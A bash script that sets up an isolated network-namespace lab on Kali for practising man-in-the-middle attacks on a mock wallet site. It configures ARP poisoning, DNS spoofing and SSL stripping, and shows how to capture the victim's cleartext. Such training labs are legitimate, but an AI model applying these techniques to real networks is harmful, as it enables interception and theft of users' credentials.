#!/usr/bin/env bash
# Build a self-contained MITM lab inside Kali using network namespaces.
# LAB USE ONLY. Linux only (run on Kali as root). Nothing outside Kali is touched.
#
# Topology (all on one L2 bridge in the main namespace):
#   labbr0  = the "LAN" switch + gateway 10.0.0.1 + the wallet server :443
#   victim ns   lab0 10.0.0.2  default->10.0.0.1   (runs victim.py)
#   attacker ns lab0 10.0.0.3  default->10.0.0.1   (runs `attack run`)
#
# The attacker ns poisons victim<->10.0.0.1, spoofs DNS for the wallet domain,
# and REDIRECTs :80 into the strip proxy. Tearing the namespaces down (the _down
# script) removes every iptables/route/forwarding change automatically.
set -euo pipefail

if [[ $EUID -ne 0 ]]; then echo "run as root:  sudo bash $0" >&2; exit 1; fi
if [[ "$(uname -s)" != "Linux" ]]; then echo "Linux/Kali only." >&2; exit 1; fi

BR=labbr0
GW=10.0.0.1
VIC=10.0.0.2
ATK=10.0.0.3
MASK=24
DOMAIN="${WALLET_DOMAIN:-wallet.lab.test}"

HERE="$(cd "$(dirname "$0")" && pwd)"
# The attacker tool lives next to demo-lab in the repo (../attacker). Resolve it
# relative to this script so the lab works wherever the repo is cloned; override
# with REPO_ATTACKER=/path if your layout differs.
if [[ -n "${REPO_ATTACKER:-}" ]]; then
  :
elif [[ -d "$HERE/../attacker" ]]; then
  REPO_ATTACKER="$(cd "$HERE/../attacker" && pwd)"
else
  REPO_ATTACKER="$HERE/../attacker"
fi

echo "[lab] tearing down any previous lab…"
ip netns del victim   2>/dev/null || true
ip netns del attacker 2>/dev/null || true
ip link  del "$BR"    2>/dev/null || true

echo "[lab] creating bridge $BR (gateway $GW)…"
ip link add "$BR" type bridge
# keep bridged IP traffic out of iptables FORWARD if br_netfilter is loaded
[[ -e /proc/sys/net/bridge/bridge-nf-call-iptables ]] && \
  sysctl -qw net.bridge.bridge-nf-call-iptables=0 || true
ip addr add "$GW/$MASK" dev "$BR"
ip link set "$BR" up

echo "[lab] creating namespaces + veth links…"
ip netns add victim
ip netns add attacker
ip link add lab0 netns victim   type veth peer name v-vic
ip link add lab0 netns attacker type veth peer name v-atk
ip link set v-vic master "$BR"; ip link set v-vic up
ip link set v-atk master "$BR"; ip link set v-atk up

echo "[lab] configuring victim ns ($VIC)…"
ip netns exec victim ip link set lo up
ip netns exec victim ip link set lab0 up
ip netns exec victim ip addr add "$VIC/$MASK" dev lab0
ip netns exec victim ip route add default via "$GW"

echo "[lab] configuring attacker ns ($ATK)…"
ip netns exec attacker ip link set lo up
ip netns exec attacker ip link set lab0 up
ip netns exec attacker ip addr add "$ATK/$MASK" dev lab0
ip netns exec attacker ip route add default via "$GW"
ip netns exec attacker sysctl -qw net.ipv4.ip_forward=1
ip netns exec attacker sysctl -qw net.ipv4.conf.all.rp_filter=0
ip netns exec attacker sysctl -qw net.ipv4.conf.lab0.rp_filter=0
# The DNS spoofer answers the victim's query directly. Do NOT also let the kernel
# forward that query to the real gateway: nothing listens on 10.0.0.1:53 in this
# lab, so the forwarded query draws an ICMP port-unreachable that reaches the
# victim's connected UDP socket as ECONNREFUSED, beating the spoofed reply and
# failing resolution (EAI_AGAIN). A real network has a real DNS server there, so
# this does not arise outside the lab. Drop the forwarded DNS; the spoof remains.
ip netns exec attacker iptables -A FORWARD -p udp --dport 53 -j DROP

echo "[lab] making the ARP poison land reliably in this nested lab…"
VIC_MAC="$(ip netns exec victim cat /sys/class/net/lab0/address)"
BR_MAC="$(cat /sys/class/net/$BR/address)"
# Pin the attacker's OWN view of the real gateway to the bridge MAC, permanently.
# Without this the attacker's ARP responder (below) would also answer the
# attacker's own who-has for the gateway, making the attacker believe the gateway
# is itself -- so it could neither forward the victim's traffic nor reach the
# real server for the SSL-strip upstream. A permanent entry ignores ARP, so the
# responder cannot poison the attacker; the victim (no static entry) still is.
ip netns exec attacker ip neigh replace "$GW" lladdr "$BR_MAC" dev lab0 nud permanent
# Surgically stop the real gateway from answering the VICTIM's ARP (so the
# attacker's responder + poison win and are never re-corrected), WHILE still
# letting it answer the attacker -- the arp_dns worker resolves the gateway MAC
# via a real ARP at startup, so a blunt silence breaks the tool. We drop only
# the gateway's ARP *replies* addressed to the victim's MAC.
if command -v arptables >/dev/null 2>&1; then
  arptables -F 2>/dev/null || true
  arptables -A OUTPUT -o "$BR" --opcode Reply -s "$GW" --destination-mac "$VIC_MAC" -j DROP
  echo "[lab]   arptables: gateway ARP replies to victim ($VIC_MAC) dropped"
else
  echo "[lab]   WARNING: arptables not found -- ARP poisoning may be unreliable" >&2
fi

echo "[lab] victim DNS -> $GW (so the DNS spoof has something to intercept)…"
mkdir -p /etc/netns/victim
echo "nameserver $GW" > /etc/netns/victim/resolv.conf

echo "[lab] generating wallet cert + starting the wallet server on $GW:443…"
WALLET_DOMAIN="$DOMAIN" bash "$HERE/make_certs.sh" >/dev/null
pkill -f "$HERE/server.py" 2>/dev/null || true
WALLET_DOMAIN="$DOMAIN" WALLET_HTTPS_PORT=443 WALLET_HTTP_PORT=8081 \
  nohup python3 "$HERE/server.py" >"$HERE/server.log" 2>&1 &
sleep 1

echo "[lab] starting attacker ARP responder (answers who-has $GW)…"
pkill -f "$HERE/arp_responder.py" 2>/dev/null || true
RESP_IFACE=lab0 RESP_GW="$GW" \
  nohup ip netns exec attacker python3 "$HERE/arp_responder.py" \
  >"$HERE/arp_responder.log" 2>&1 &
sleep 1

# The attacker's self-check degrades unless it sees the victim's traffic being
# *forwarded* (proof the MITM isn't black-holing). SSL strip and DNS spoof
# INTERCEPT rather than forward, so a victim that only hits the wallet produces
# no forwarded flow. A real phone always has ordinary background traffic that
# does get forwarded; we stand that in with a steady ping to the gateway.
echo "[lab] starting victim background traffic (ping $GW) to satisfy the forwarding check…"
pkill -f "netns-victim-bg-ping" 2>/dev/null || true
nohup ip netns exec victim bash -c "exec -a netns-victim-bg-ping ping -i 1 $GW" \
  >/dev/null 2>&1 &
sleep 1

cat <<EOF

==================================================================
 LAB IS UP.  domain=$DOMAIN  gateway/server=$GW
 attacker ns=$ATK   victim ns=$VIC
==================================================================

Open THREE terminals on Kali and run one block in each:

 1) ATTACK (ARP + DNS + SSL strip):
    cd "$REPO_ATTACKER"
    sudo env ATTACK_LAB_IGNORE_FORWARDING_CHECK=1 ip netns exec attacker \\
        python3 -m attack run --authorized --ssl-strip \\
        --domain $DOMAIN --vps-ip $GW --interface lab0 --expected-subnet 10.0.0.0/24
    # The env flag is REQUIRED in this isolated lab (see demo-lab/README.md "Why").
    # wait ~10s until the status line shows the victim and ssl_strip=…

 2) WATCH THE WIRE (cleartext the victim leaks):
    sudo tcpdump -i $BR -An 'tcp port 80 or udp port 53'

 3) VICTIM (run AFTER the attack is poisoning, ~10s in):
    sudo ip netns exec victim python3 "$HERE/victim.py" http://$DOMAIN/

 Check the poison landed (victim's $GW entry should show the attacker's MAC):
    sudo ip netns exec victim ip neigh show $GW
    sudo ip netns exec attacker cat /sys/class/net/lab0/address   # the attacker's MAC

 Wallet server log:   tail -f "$HERE/server.log"
 ARP responder log:   tail -f "$HERE/arp_responder.log"
 Tear everything down (also stops the server, reverts all changes):
    sudo bash "$HERE/netns_lab_down.sh"
EOF
